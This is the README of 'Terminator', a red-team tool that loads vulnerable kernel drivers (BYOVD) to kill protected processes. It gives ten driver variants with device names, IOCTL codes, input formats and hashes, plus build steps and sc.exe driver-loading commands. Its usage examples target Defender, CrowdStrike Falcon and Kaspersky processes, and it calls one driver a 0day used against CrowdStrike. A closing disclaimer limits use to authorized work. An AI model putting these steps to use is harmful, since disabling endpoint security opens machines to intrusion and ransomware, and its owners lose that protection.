# Terminator - Red Team Process Killer

A collection of kernel-mode process termination tools leveraging vulnerable drivers (BYOVD) to kill protected processes from user mode.

## Project Structure

```
Terminator/
├── src/                     # C++ sources (one file per driver variant)
│   ├── terminator.hpp       # Shared class interface
│   ├── terminator_STProcessMonitorDriver.cpp
│   ├── Terminator_libwasys.cpp
│   ├── terminator_MonProcessControl.cpp
│   ├── terminator_DCRCVDrv.cpp
│   ├── terminator_Alinubx.cpp
│   ├── terminator_wsftprm.cpp
│   ├── terminator_viragt64.cpp
│   ├── terminator_GoFly64.cpp
│   ├── terminator_eb.cpp
│   └── terminator_PoisonX.cpp
├── driver/                  # Vulnerable drivers (included)
│   ├── ProcessMonitorDriver.sys   # STProcessMonitorDriver
│   ├── ilbwasys.sys
│   ├── MonProcessControl.sys
│   ├── DCRCVDrv.sys
│   ├── Alinubx.sys
│   ├── wsftprm.sys
│   ├── viragt64.sys
│   ├── GoFly64.sys
│   ├── eb.sys
│   └── PoisonX.sys
├── dist/                    # Compiled executables (build output)
├── build.ps1                # Build script for all variants
├── LICENSE
└── README.md
```

## Compilation

Requires MinGW-w64 (GCC) on Windows.

### Build everything

```powershell
powershell -ExecutionPolicy Bypass -File build.ps1
```

### Build a single variant

```powershell
powershell -ExecutionPolicy Bypass -File build.ps1 -Variant DCRCVDrv
```

### Manual build

```powershell
g++ --% src\<variant>.cpp -o dist\terminator_<Variant>.exe -Oz -ffunction-sections -fdata-sections -static -static-libgcc -static-libstdc++ -Wl,--gc-sections -W
```

Flags breakdown:

| Flag | Purpose |
|------|---------|
| `--%` | PowerShell stop-parsing token (passes args literally to g++) |
| `-Oz` | Optimize for minimum size |
| `-ffunction-sections` / `-fdata-sections` | Place each function/data in separate section |
| `-static` / `-static-libgcc` / `-static-libstdc++` | Static linking (no runtime DLL dependencies) |
| `-Wl,--gc-sections` | Linker garbage-collects unused sections |
| `-W` | Enable warnings |

Output: standalone static executables in `dist/`.

## Technical Focus

All variants share a common architecture:
- Enumerate running processes via `CreateToolhelp32Snapshot()`
- Case-insensitively match target process names
- Continuously monitor for target processes (300 ms interval)
- Send kernel-mode termination IOCTLs to the vulnerable driver

### Variants

| Variant | Executable | Driver Device | IOCTL | Input | Notes |
|---------|------------|---------------|-------|-------|-------|
| STProcessMonitorDriver | `dist\terminator_STProcessMonitorDriver.exe` | `\\.\STProcessMonitorDriver` | `0xB822200C` | 8 bytes (ULONG64 PID) | CVE-2026-0828 related |
| libwasys | `dist\terminator_libwasys.exe` | `\\.\WasysControl` | `0x22E00C` | 4 bytes (DWORD PID) | Direct IOCTL |
| MonProcessControl | `dist\terminator_MonProcessControl.exe` | `\\.\MonProcessControl` | `0x0022400C` | 4 bytes (DWORD PID) | Requires relocation to `C:\HONOR\MagicAnimation\MagicSpaceTurbo.exe` due to path check |
| DCRCVDrv | `dist\terminator_DCRCVDrv.exe` | `\\.\DCRCVDRV_U` | `0x2205C0` | 4 bytes (DWORD PID) | Cruciferra BYOVD driver (MocoMsys), input length check is `>= 4` |
| Alinubx | `dist\terminator_Alinubx.exe` | `\\.\Alinubx` | `0x222024` | 8 bytes (DWORD PID + DWORD exit status) | Cruciferra BYOVD driver (CnCrypt), exit status `0` = normal termination path |
| wsftprm | `dist\terminator_wsftprm.exe` | `\\.\Warsaw_PM` | `0x22201C` | 1036 bytes (PID as DWORD in first 4 bytes) | Warsaw / Topaz OFD, CVE-2023-52271, not on MS blocklist |
| viragt64 | `dist\terminator_viragt64.exe` | `\\.\viragtlt` | `0x82730030` | 500 bytes (process **name**) | Kills by process name, not by PID |
| GoFly64 | `dist\terminator_GoFly64.exe` | `\\.\GoFly` | `0x12227A` | 4 bytes (DWORD PID) | WFP network filter (Nanjing Siyanrui), also abused in the wild |
| eb | `dist\terminator_eb.exe` | `\\.\eb` | `0x222024` | 4 bytes (DWORD PID) | eb.sys rootkit driver, research by @j3h4ck |
| PoisonX | `dist\terminator_PoisonX.exe` | `\\.\{F8284233-48F4-4680-ADDD-F8284233}` | `0x22E010` | ASCII decimal PID string | Microsoft HCP signed (2025), 0day used against CrowdStrike Falcon |

### Driver Hashes (SHA256)

| Driver | SHA256 |
|--------|--------|
| `ProcessMonitorDriver.sys` | `48b70203fd265d135704d84ac8406774d95bb424ce5b41c41db65672e6bbb1ca` |
| `ilbwasys.sys` | `9ab46d69339ad7d388f8e49b4fea0171f18ccb9c6ab68129129859405fd8e961` |
| `MonProcessControl.sys` | `6972a74a659063b40687dd10ccc52451507b0b5ebb1e2d6251797d1f50390a7c` |
| `DCRCVDrv.sys` | `87e8d39db624f37d3e77aedf487a2dfd197f71a4730ea74f4e7a4341deaec2ff` |
| `Alinubx.sys` | `611b3ba687b7f46319a19609605ddfe5225e6d85277d8e923eea3fdb6f7b5b61` |
| `wsftprm.sys` | `ff5dbdcf6d7ae5d97b6f3ef412df0b977ba4a844c45b30ca78c0eeb2653d69a8` |
| `viragt64.sys` | `58a74dceb2022cd8a358b92acd1b48a5e01c524c3b0195d7033e4bd55eff4495` |
| `GoFly64.sys` | `2fdfdd13a0c548bb68c9d5aa8599a9265d4659da3e237fe7a42ac6ac06b9a06a` |
| `eb.sys` | `97bd65e98cdc4e93d49edd4ea905d43a61244df0fd3323e6649330de3b1be091` |
| `PoisonX.sys` | `a5035cbd6c31616288aa66d98e5a25441ee38651fb5f330676319f921bb816a4` |

### Code Analysis

**`Terminator::GetProcessPids()`**
- Creates a snapshot via `CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS)`
- Iterates all processes with `Process32First`/`Process32Next`
- Case-insensitive match against target process names
- Returns vector of matching PIDs

**`Terminator::ProcessKill()`**
- Opens a handle to the vulnerable driver device
- Enters an infinite monitoring loop (300 ms interval)
- For each discovered PID, sends the variant's kill IOCTL
- Logs only on kill attempts

**`Relocate()` (MonProcessControl only)**
- Copies the executable to `C:\HONOR\MagicAnimation\MagicSpaceTurbo.exe`
- Relaunches from there to bypass the driver's path validation
- Cleans up after execution

## Usage Guide

### Prerequisites

Load the appropriate vulnerable driver (requires Administrator):

```cmd
:: STProcessMonitorDriver
sc.exe create STProcessMonitorDriver type=kernel binPath=C:\Path\To\Terminator\driver\ProcessMonitorDriver.sys
sc.exe start STProcessMonitorDriver

:: libwasys
sc.exe create WasysControl type=kernel binPath=C:\Path\To\Terminator\driver\ilbwasys.sys
sc.exe start WasysControl

:: MonProcessControl
sc.exe create MonProcessControl type=kernel binPath=C:\Path\To\Terminator\driver\MonProcessControl.sys
sc.exe start MonProcessControl

:: DCRCVDrv
sc.exe create dcrc type=kernel binPath=C:\Path\To\Terminator\driver\DCRCVDrv.sys
sc.exe start dcrc

:: Alinubx
sc.exe create alinbx type=kernel binPath=C:\Path\To\Terminator\driver\Alinubx.sys
sc.exe start alinbx

:: wsftprm
sc.exe create wsftprm type=kernel binPath=C:\Path\To\Terminator\driver\wsftprm.sys
sc.exe start wsftprm

:: viragt64
sc.exe create viragt64 type=kernel binPath=C:\Path\To\Terminator\driver\viragt64.sys
sc.exe start viragt64

:: GoFly64
sc.exe create GoFly64 type=kernel binPath=C:\Path\To\Terminator\driver\GoFly64.sys
sc.exe start GoFly64

:: eb
sc.exe create eb type=kernel binPath=C:\Path\To\Terminator\driver\eb.sys
sc.exe start eb

:: PoisonX
sc.exe create PoisonX type=kernel binPath=C:\Path\To\Terminator\driver\PoisonX.sys
sc.exe start PoisonX
```

### Run Terminator

All variants use the same syntax:

```cmd
<terminator_exe> -proc <process_name1> [process_name2] ...
```

Examples:

```cmd
dist\terminator_STProcessMonitorDriver.exe -proc notepad.exe
dist\terminator_libwasys.exe -proc msmpeng.exe csrss.exe
dist\terminator_MonProcessControl.exe -proc antivirus.exe
dist\terminator_DCRCVDrv.exe -proc msmpeng.exe
dist\terminator_Alinubx.exe -proc msmpeng.exe csrss.exe
dist\terminator_wsftprm.exe -proc msmpeng.exe avp.exe
dist\terminator_viragt64.exe -proc csrss.exe
dist\terminator_GoFly64.exe -proc MsMpEng.exe NisSrv.exe
dist\terminator_eb.exe -proc CSFalconService.exe
dist\terminator_PoisonX.exe -proc MSASCui.exe
```

### Output

```
[+] Connected to driver. Monitoring for processes...
[*] Sending IOCTL 0xB822200C to terminate PID 4188...
[+] Success! IOCTL sent for PID 4188.
```

For MonProcessControl, relocation messages appear first if not already in the expected path.

## Disclaimer

> **This tool is for authorized security research and red team exercises only.**
>
> Unauthorized use against systems you do not own or have explicit permission to test is illegal. The author assumes no liability for misuse. Ensure you have written authorization before deploying in any environment.
>
> The vulnerable drivers are intentionally flawed for demonstration purposes and should **never** be deployed in production.
